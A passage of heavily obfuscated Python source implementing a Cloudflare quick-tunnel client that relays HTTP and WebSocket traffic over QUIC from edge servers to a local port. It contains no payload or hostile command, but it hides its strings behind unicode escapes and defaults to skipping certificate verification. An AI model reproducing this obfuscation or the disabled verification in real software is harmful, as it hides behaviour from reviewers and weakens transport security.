                O0_var_1504.close()
            except OSError:
                pass

    def run(self):
        O0_var_1505 = None
        try:
            self.sock = O0_fn_26(self.origin)
            self.send_handshake()
            response = http.client.HTTPResponse(self.sock, method=codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'))
            response.begin()
            if response.status != 101:
                self.session.write_response(self.state[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')], codecs.decode('\\u006f\\u0072\\u0069\\u0067\\u0069\\u006e\\u0020\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074\\u0020\\u0075\\u0070\\u0067\\u0072\\u0061\\u0064\\u0065\\u0020\\u0072\\u0065\\u006a\\u0065\\u0063\\u0074\\u0065\\u0064\\u003a\\u0020\\u0025\\u0064', 'unicode_escape') % response.status, [(QUIC_META_STATUS, str(response.status))], True)
                try:
                    self.sock.close()
                except OSError:
                    pass
                return
            O0_var_1506 = [(QUIC_META_STATUS, str(response.status))]
            for O0_var_1507, O0_var_1508 in response.getheaders():
                O0_var_1509 = O0_var_1507.lower()
                if O0_var_1509 in (codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0066\\u0065\\u0072\\u002d\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')):
                    continue
                if O0_var_1509.startswith(codecs.decode('\\u0063\\u0066\\u002d\\u0069\\u006e\\u0074\\u002d', 'unicode_escape')) or O0_var_1509.startswith(codecs.decode('\\u0063\\u0066\\u002d\\u0063\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u0064\\u002d', 'unicode_escape')) or O0_var_1509.startswith(codecs.decode('\\u0063\\u0066\\u002d\\u0070\\u0072\\u006f\\u0078\\u0079\\u002d', 'unicode_escape')):
                    continue
                O0_var_1506.append((QUIC_META_HEADER + codecs.decode('\\u003a', 'unicode_escape') + O0_var_1507, O0_var_1508))
            self.session.write_response(self.state[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')], codecs.decode('', 'unicode_escape'), O0_var_1506, False)
            O0_var_1505 = threading.Thread(target=self.write_to_origin, daemon=True)
            O0_var_1505.start()
            self.pump_origin()
        except Exception as exc:
            self.log.warning(codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074\\u0020\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0020\\u0025\\u0064\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), self.state[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].id, exc)
            self.session.respond(self.state, str(exc), 502)
        finally:
            self.stop()
            if O0_var_1505 is not None:
                O0_var_1505.join(timeout=1)

    def pump_origin(self):
        if not self.stopped.is_set():
            try:
                O0_var_1510 = self.sock.recv(65536)
            except OSError:
                O0_var_1510 = b''
            if O0_var_1510 and (not self.stopped.is_set()):
                self.state[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].write(O0_var_1510, False)
            while not self.stopped.is_set():
                try:
                    O0_var_1511 = self.sock.recv(65536)
                except OSError:
                    O0_var_1511 = b''
                if not O0_var_1511:
                    break
                self.state[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].write(O0_var_1511, False)
            if not self.stopped.is_set():
                self.state[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].write(b'', True)

    def write_to_origin(self):
        while not self.stopped.is_set():
            try:
                O0_var_1512 = self.incoming.get(timeout=0.5)
            except queue.Empty:
                continue
            if O0_var_1512 is None:
                try:
                    self.sock.shutdown(socket.SHUT_WR)
                except OSError:
                    pass
                return
            try:
                self.sock.sendall(O0_var_1512)
            except OSError:
                self.stopped.set()
                return

    def send_handshake(self):
        O0_var_1513 = urlsplit(self.origin)
        O0_var_1514 = self.request[codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')] if self.request[codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')].startswith(codecs.decode('\\u002f', 'unicode_escape')) else codecs.decode('\\u002f', 'unicode_escape') + self.request[codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')]
        O0_var_1515 = [codecs.decode('\\u0047\\u0045\\u0054\\u0020\\u0025\\u0073\\u0020\\u0048\\u0054\\u0054\\u0050\\u002f\\u0031\\u002e\\u0031', 'unicode_escape') % O0_var_1514]
        O0_var_1516 = O0_var_1517 = O0_var_1518 = False
        for O0_var_1519, O0_var_1520 in self.request[codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape')]:
            O0_var_1521 = O0_var_1519.lower()
            if O0_var_1521 in (codecs.decode('\\u0068\\u006f\\u0073\\u0074', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u0075\\u0070\\u0067\\u0072\\u0061\\u0064\\u0065', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'), codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0066\\u0065\\u0072\\u002d\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape')):
                continue
            if O0_var_1521 == codecs.decode('\\u0073\\u0065\\u0063\\u002d\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074\\u002d\\u006b\\u0065\\u0079', 'unicode_escape'):
                O0_var_1516 = True
            elif O0_var_1521 == codecs.decode('\\u0073\\u0065\\u0063\\u002d\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074\\u002d\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'):
                O0_var_1517 = True
            elif O0_var_1521 == codecs.decode('\\u006f\\u0072\\u0069\\u0067\\u0069\\u006e', 'unicode_escape'):
                O0_var_1518 = True
            O0_var_1515.append(codecs.decode('\\u0025\\u0073\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % (O0_var_1519, O0_var_1520))
        O0_var_1515.append(codecs.decode('\\u0048\\u006f\\u0073\\u0074\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % O0_var_1513.netloc)
        if not O0_var_1518 and self.request.get(codecs.decode('\\u0068\\u006f\\u0073\\u0074', 'unicode_escape')):
            O0_var_1515.append(codecs.decode('\\u004f\\u0072\\u0069\\u0067\\u0069\\u006e\\u003a\\u0020\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0025\\u0073', 'unicode_escape') % self.request[codecs.decode('\\u0068\\u006f\\u0073\\u0074', 'unicode_escape')])
        if not O0_var_1516:
            O0_var_1515.append(codecs.decode('\\u0053\\u0065\\u0063\\u002d\\u0057\\u0065\\u0062\\u0053\\u006f\\u0063\\u006b\\u0065\\u0074\\u002d\\u004b\\u0065\\u0079\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % base64.b64encode(secrets.token_bytes(16)).decode())
        if not O0_var_1517:
            O0_var_1515.append(codecs.decode('\\u0053\\u0065\\u0063\\u002d\\u0057\\u0065\\u0062\\u0053\\u006f\\u0063\\u006b\\u0065\\u0074\\u002d\\u0056\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e\\u003a\\u0020\\u0031\\u0033', 'unicode_escape'))
        O0_var_1515.append(codecs.decode('\\u0043\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u003a\\u0020\\u0055\\u0070\\u0067\\u0072\\u0061\\u0064\\u0065', 'unicode_escape'))
        O0_var_1515.append(codecs.decode('\\u0055\\u0070\\u0067\\u0072\\u0061\\u0064\\u0065\\u003a\\u0020\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape'))
        self.sock.sendall((codecs.decode('\\u000d\\u000a', 'unicode_escape').join(O0_var_1515) + codecs.decode('\\u000d\\u000a\\u000d\\u000a', 'unicode_escape')).encode(codecs.decode('\\u006c\\u0061\\u0074\\u0069\\u006e\\u002d\\u0031', 'unicode_escape')))

class QuicSession:

    def __init__(self, O0_var_1522, O0_var_1523, O0_var_1524, O0_var_1525, O0_var_1526, O0_var_1527, O0_var_1528):
        self.conn = O0_var_1522
        self.origin = O0_var_1523
        self.account_tag = O0_var_1524
        self.tunnel_secret = O0_var_1525
        self.tunnel_id = O0_var_1526
        self.conn_index = O0_var_1527
        self.log = O0_var_1528
        self.control = None
        self.requests = {}
        self.relays = set()
        self.stopped = False
        self._done = threading.Event()
        self._error = None
        O0_var_1522.on_stream = self.accept_stream
        O0_var_1522.on_stream_data = self.receive_stream
        O0_var_1522.on_stream_end = self.end_stream
        O0_var_1522.on_close = self.stop

    def run(self):
        O0_var_1529 = self.conn.open_stream()
        self.control = ControlStream(self.conn, O0_var_1529.id, self.log)
        self.control.start(self.account_tag, self.tunnel_secret, self.tunnel_id, self.conn_index)
        self._done.wait()
        if self._error is not None:
            raise self._error

    def run_async(self):
        threading.Thread(target=self.run, daemon=True, name=codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u002d\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e', 'unicode_escape')).start()

    def stop(self, O0_var_1530=None):
        if self.stopped:
            return
        self.stopped = True
        self.requests.clear()
        for O0_var_1531 in list(self.relays):
            O0_var_1531.stop()
        self.relays.clear()
        self._error = O0_var_1530
        self._done.set()

    def accept_stream(self, O0_var_1532):
        if O0_var_1532.id & 3 != 1:
            return
        self.requests[O0_var_1532.id] = {codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape'): O0_var_1532, codecs.decode('\\u0062\\u0075\\u0066\\u0066\\u0065\\u0072', 'unicode_escape'): b'', codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): b'', codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape'): None, codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape'): False, codecs.decode('\\u0072\\u0065\\u006c\\u0061\\u0079', 'unicode_escape'): None, codecs.decode('\\u0065\\u006e\\u0064\\u0065\\u0064', 'unicode_escape'): False, codecs.decode('\\u0073\\u0065\\u0072\\u0076\\u0065\\u0064', 'unicode_escape'): False, codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'): False}

    def receive_stream(self, O0_var_1533, data):
        if self.control is not None and O0_var_1533.id == self.control.stream_id:
            self.control.feed(data)
            return
        O0_var_1534 = self.requests.get(O0_var_1533.id)
        if O0_var_1534 is None or O0_var_1534[codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')]:
            return
        if O0_var_1534[codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape')] is None:
            O0_var_1534[codecs.decode('\\u0062\\u0075\\u0066\\u0066\\u0065\\u0072', 'unicode_escape')] += data
            self.parse_request(O0_var_1534)
        elif data:
            if O0_var_1534[codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')] and O0_var_1534[codecs.decode('\\u0072\\u0065\\u006c\\u0061\\u0079', 'unicode_escape')] is not None:
                O0_var_1534[codecs.decode('\\u0072\\u0065\\u006c\\u0061\\u0079', 'unicode_escape')].feed(data)
            else:
                O0_var_1534[codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape')] += data
        self.maybe_serve(O0_var_1534)

    def end_stream(self, O0_var_1535):
        if self.control is not None and O0_var_1535.id == self.control.stream_id:
            self.control.finished = True
            return
        O0_var_1536 = self.requests.get(O0_var_1535.id)
        if O0_var_1536 is None:
            return
        O0_var_1536[codecs.decode('\\u0065\\u006e\\u0064\\u0065\\u0064', 'unicode_escape')] = True
        if O0_var_1536[codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')] and O0_var_1536[codecs.decode('\\u0072\\u0065\\u006c\\u0061\\u0079', 'unicode_escape')] is not None:
            O0_var_1536[codecs.decode('\\u0072\\u0065\\u006c\\u0061\\u0079', 'unicode_escape')].feed(None)
            return
        if O0_var_1536[codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape')] is not None:
            self.maybe_serve(O0_var_1536)
        else:
            self.requests.pop(O0_var_1535.id, None)

    def parse_request(self, O0_var_1537):
        O0_var_1538 = O0_var_1537[codecs.decode('\\u0062\\u0075\\u0066\\u0066\\u0065\\u0072', 'unicode_escape')]
        if len(O0_var_1538) < len(QUIC_DATA_STREAM_PREAMBLE):
            return
        if O0_var_1538[:len(QUIC_DATA_STREAM_SIGNATURE)] != QUIC_DATA_STREAM_SIGNATURE:
            self.log.warning(codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0020\\u0025\\u0064\\u0020\\u0069\\u0073\\u0020\\u006e\\u006f\\u0074\\u0020\\u0061\\u0020\\u0076\\u0031\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0064\\u0061\\u0074\\u0061\\u0020\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape'), O0_var_1537[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].id)
            O0_var_1537[codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')] = True
            return
        if O0_var_1538[6:8] != b'01':
            self.log.warning(codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0020\\u0025\\u0064\\u0020\\u0075\\u0073\\u0065\\u0073\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0070\\u0072\\u006f\\u0074\\u006f\\u0063\\u006f\\u006c\\u0020\\u0025\\u0073', 'unicode_escape'), O0_var_1537[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].id, O0_var_1538[6:8].decode(codecs.decode('\\u006c\\u0061\\u0074\\u0069\\u006e\\u002d\\u0031', 'unicode_escape')))
            O0_var_1537[codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')] = True
            return
        O0_var_1539, O0_var_1540 = O0_fn_14(O0_var_1538[len(QUIC_DATA_STREAM_PREAMBLE):])
        if not O0_var_1539:
            return
        try:
            O0_var_1541 = O0_fn_20(O0_var_1539[0])
        except Exception as exc:
            self.log.warning(codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0020\\u0025\\u0064\\u0020\\u0068\\u0061\\u0073\\u0020\\u0061\\u006e\\u0020\\u0075\\u006e\\u0072\\u0065\\u0061\\u0064\\u0061\\u0062\\u006c\\u0065\\u0020\\u0043\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0052\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), O0_var_1537[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].id, exc)
            O0_var_1537[codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')] = True
            return
        O0_var_1537[codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape')] = O0_var_1540
        O0_var_1537[codecs.decode('\\u0062\\u0075\\u0066\\u0066\\u0065\\u0072', 'unicode_escape')] = b''
        try:
            O0_var_1537[codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape')] = O0_fn_40(O0_var_1541)
            if O0_var_1537[codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape')][codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')] == QUIC_CONNECTION_TYPE[codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')]:
                O0_var_1537[codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')] = True
        except Exception as exc:
            self.log.warning(codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0020\\u0025\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), O0_var_1537[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].id, exc)
            O0_var_1537[codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')] = True
            self.respond(O0_var_1537, str(exc), 502)

    def maybe_serve(self, O0_var_1542):
        if O0_var_1542[codecs.decode('\\u0073\\u0065\\u0072\\u0076\\u0065\\u0064', 'unicode_escape')] or O0_var_1542[codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape')] is None or O0_var_1542[codecs.decode('\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')] or (not O0_fn_41(O0_var_1542)):
            return
        O0_var_1542[codecs.decode('\\u0073\\u0065\\u0072\\u0076\\u0065\\u0064', 'unicode_escape')] = True
        self.serve_request(O0_var_1542)

    def serve_request(self, O0_var_1543):
        O0_var_1544 = O0_var_1543[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')]
        request = O0_var_1543[codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape')]
        if request[codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')] == QUIC_CONNECTION_TYPE[codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')]:
            self.serve_websocket(O0_var_1543)
            return
        if request[codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')] != QUIC_CONNECTION_TYPE[codecs.decode('\\u0068\\u0074\\u0074\\u0070', 'unicode_escape')]:
            threading.Thread(target=self.respond, args=(O0_var_1543, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u0020\\u0074\\u0079\\u0070\\u0065\\u0020\\u0025\\u0064\\u0020\\u0069\\u0073\\u0020\\u006e\\u006f\\u0074\\u0020\\u0070\\u0072\\u006f\\u0078\\u0069\\u0065\\u0064\\u0020\\u006f\\u0076\\u0065\\u0072\\u0020\\u0051\\u0055\\u0049\\u0043\\u0020\\u0079\\u0065\\u0074', 'unicode_escape') % request[codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')], 502), daemon=True).start()
            return
        threading.Thread(target=self._proxy_http, args=(O0_var_1543,), daemon=True).start()

    def _proxy_http(self, O0_var_1545):
        O0_var_1546 = O0_var_1545[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')]
        request = O0_var_1545[codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape')]
        try:
            response = O0_fn_27(self.origin, request[codecs.decode('\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape')], request[codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')], request[codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape')], O0_var_1545[codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape')])
            O0_var_1547 = response[codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape')]
            O0_var_1548 = [(QUIC_META_STATUS, str(200 if response[codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')] == 101 else response[codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')]))]
            O0_var_1549 = False
            for O0_var_1550, O0_var_1551 in response[codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape')]:
                O0_var_1552 = O0_var_1550.lower()
                if O0_var_1552 == codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0066\\u0065\\u0072\\u002d\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'):
                    continue
                if O0_var_1552 == codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'):
                    O0_var_1549 = True
                O0_var_1548.append((QUIC_META_HEADER + codecs.decode('\\u003a', 'unicode_escape') + O0_var_1550, O0_var_1551))
            if not O0_var_1549:
                O0_var_1553 = O0_fn_22(request[codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')])
                if O0_var_1553:
                    O0_var_1548.append((QUIC_META_HEADER + codecs.decode('\\u003a\\u0043\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'), O0_var_1553))
            self.write_response(O0_var_1546, codecs.decode('', 'unicode_escape'), O0_var_1548, False)
            while True:
                O0_var_1554 = O0_var_1547.read(65536)
                if not O0_var_1554:
                    break
                O0_var_1546.write(O0_var_1554, False)
            O0_var_1546.write(b'', True)
        except Exception as exc:
            self.log.warning(codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0020\\u0025\\u0064\\u0020\\u0070\\u0072\\u006f\\u0078\\u0079\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), O0_var_1546.id, exc)
            self.respond(O0_var_1545, str(exc), 502)
        finally:
            if not O0_var_1545[codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')]:
                self.requests.pop(O0_var_1546.id, None)

    def serve_websocket(self, O0_var_1555):
        O0_var_1556 = QuicWebsocketRelay(self, O0_var_1555, O0_var_1555[codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape')], self.origin, self.log)
        O0_var_1555[codecs.decode('\\u0072\\u0065\\u006c\\u0061\\u0079', 'unicode_escape')] = O0_var_1556
        self.relays.add(O0_var_1556)
        if O0_var_1555[codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape')]:
            O0_var_1556.feed(O0_var_1555[codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape')])
            O0_var_1555[codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape')] = b''
        threading.Thread(target=O0_var_1556.run, daemon=True).start()

    def respond(self, O0_var_1557, O0_var_1558, status):
        self.write_response(O0_var_1557[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')], O0_var_1558, [(QUIC_META_STATUS, str(status))], True)

    def write_response(self, O0_var_1559, O0_var_1560, O0_var_1561, O0_var_1562):
        if self.stopped or O0_var_1559.send.fin:
            return
        O0_var_1559.write(QUIC_DATA_STREAM_PREAMBLE + O0_fn_21(O0_var_1560, O0_var_1561), O0_var_1562)

def O0_fn_42(logger, O0_var_1563=None, verify_certificate=False):
    O0_var_1564 = list(EDGE_HOSTS)
    secrets.SystemRandom().shuffle(O0_var_1564)
    O0_var_1565 = None
    for O0_var_1566 in O0_var_1564:
        O0_var_1567 = QuicConnection(O0_var_1566, EDGE_PORT, logger, server_name=QUIC_SERVER_NAME, alpn=QUIC_ALPN, idle_timeout=O0_var_1563 if O0_var_1563 else 30000, verify_certificate=verify_certificate)
        try:
            O0_var_1567.connect()
            logger.info(codecs.decode('\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0074\\u006f\\u0020\\u0025\\u0073\\u003a\\u0025\\u0064\\u0020\\u006f\\u0076\\u0065\\u0072\\u0020\\u0051\\u0055\\u0049\\u0043', 'unicode_escape'), O0_var_1566, EDGE_PORT)
            return O0_var_1567
        except (OSError, Exception) as exc:
            O0_var_1565 = exc
            logger.warning(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0025\\u0073\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), O0_var_1566, exc)
            try:
                O0_var_1567.close(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'))
            except Exception:
                pass
    raise OSError(codecs.decode('\\u0061\\u006c\\u006c\\u0020\\u0043\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u0020\\u0065\\u0064\\u0067\\u0065\\u0073\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % O0_var_1565)

class _ArgoLogAdapter:

    @staticmethod
    def _format(message, args):
        return message % args if args else message

    def debug(self, message, *args):
        Logger.debug(self._format(message, args))

    def info(self, message, *args):
        Logger.info(self._format(message, args))

    def warning(self, message, *args):
        Logger.warning(self._format(message, args))

    def error(self, message, *args):
        Logger.error(self._format(message, args))

def _run_domain_change_callback(O0_var_1568, O0_var_1569, O0_var_1570):
    try:
        O0_var_1568(O0_var_1569, O0_var_1570)
    except Exception as exc:
        Logger.debug(codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u0020\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e\\u0020\\u0063\\u0068\\u0061\\u006e\\u0067\\u0065\\u0020\\u0063\\u0061\\u006c\\u006c\\u0062\\u0061\\u0063\\u006b\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), exc)

class CloudflareQuickTunnel:

    def __init__(self, port, logger=None, O0_var_1571=QUICK_SERVICE, O0_var_1572=2.0, verify_certificate=None, silent=False, use_quic=False, requester=None, source=codecs.decode('\\u0061\\u0070\\u0069', 'unicode_escape')):
        if verify_certificate is None:
            verify_certificate = os.getenv(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0045\\u0044\\u0047\\u0045\\u005f\\u0049\\u004e\\u0053\\u0045\\u0043\\u0055\\u0052\\u0045', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip().lower() != codecs.decode('\\u0074\\u0072\\u0075\\u0065', 'unicode_escape')
        self.port = port
        self.origin = codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u003a\\u002f\\u002f\\u0031\\u0032\\u0037\\u002e\\u0030\\u002e\\u0030\\u002e\\u0031\\u003a\\u0025\\u0064', 'unicode_escape') % port
        self.log = logger if logger is not None else _ArgoLogAdapter()
        self.quick_service = O0_var_1571
        self.retry_seconds = O0_var_1572
        self.verify_certificate = verify_certificate
        self.silent = silent
        self.source = source
        self.transport = codecs.decode('\\u0071\\u0075\\u0069\\u0063', 'unicode_escape') if use_quic else codecs.decode('\\u0068\\u0032', 'unicode_escape')
        self.quic_failures = 0
        self.hostname = None
        self.created_at = None
        self.status = codecs.decode('\\u0061\\u006c\\u0069\\u0076\\u0065', 'unicode_escape')
        self.last_error = None
        self.last_error_at = None
        self.consecutive_failures = 0
        self.last_registered_at = None
        self.on_domain_change = None
        self.shz_name = None
        self.shz_key = None
        self.shz_key_explicit = False
        self._stop = threading.Event()
        self._thread = None
        self._sock = None
        self._conn = None
        self._requester = requester
        self._tunnel_state = {codecs.decode('\\u0070\\u0072\\u0069\\u006e\\u0074\\u0065\\u0064', 'unicode_escape'): False}

    def start(self):
        if self._thread is not None and self._thread.is_alive():
            return self.hostname
        O0_var_1573 = self._requester or O0_fn_24
        O0_var_1574, O0_var_1575, O0_var_1576, O0_var_1577 = O0_var_1573(self.quick_service)
        self.hostname = O0_var_1574 if O0_var_1574.startswith(codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f', 'unicode_escape')) else codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f', 'unicode_escape') + O0_var_1574
        self.created_at = int(time.time())
        self._stop.clear()
        self._sock = None
        self._thread = threading.Thread(target=self._run_loop, args=(O0_var_1575, O0_var_1576, O0_var_1577), daemon=True, name=codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u002d\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002d\\u0025\\u0064', 'unicode_escape') % self.port)
        self._thread.start()
        return self.hostname

    def start_guarded(self):
        try:
            return self.start()
        except Exception as exc:
            if self.source != codecs.decode('\\u006b\\u006d\\u006f\\u0064\\u0065', 'unicode_escape'):
                raise
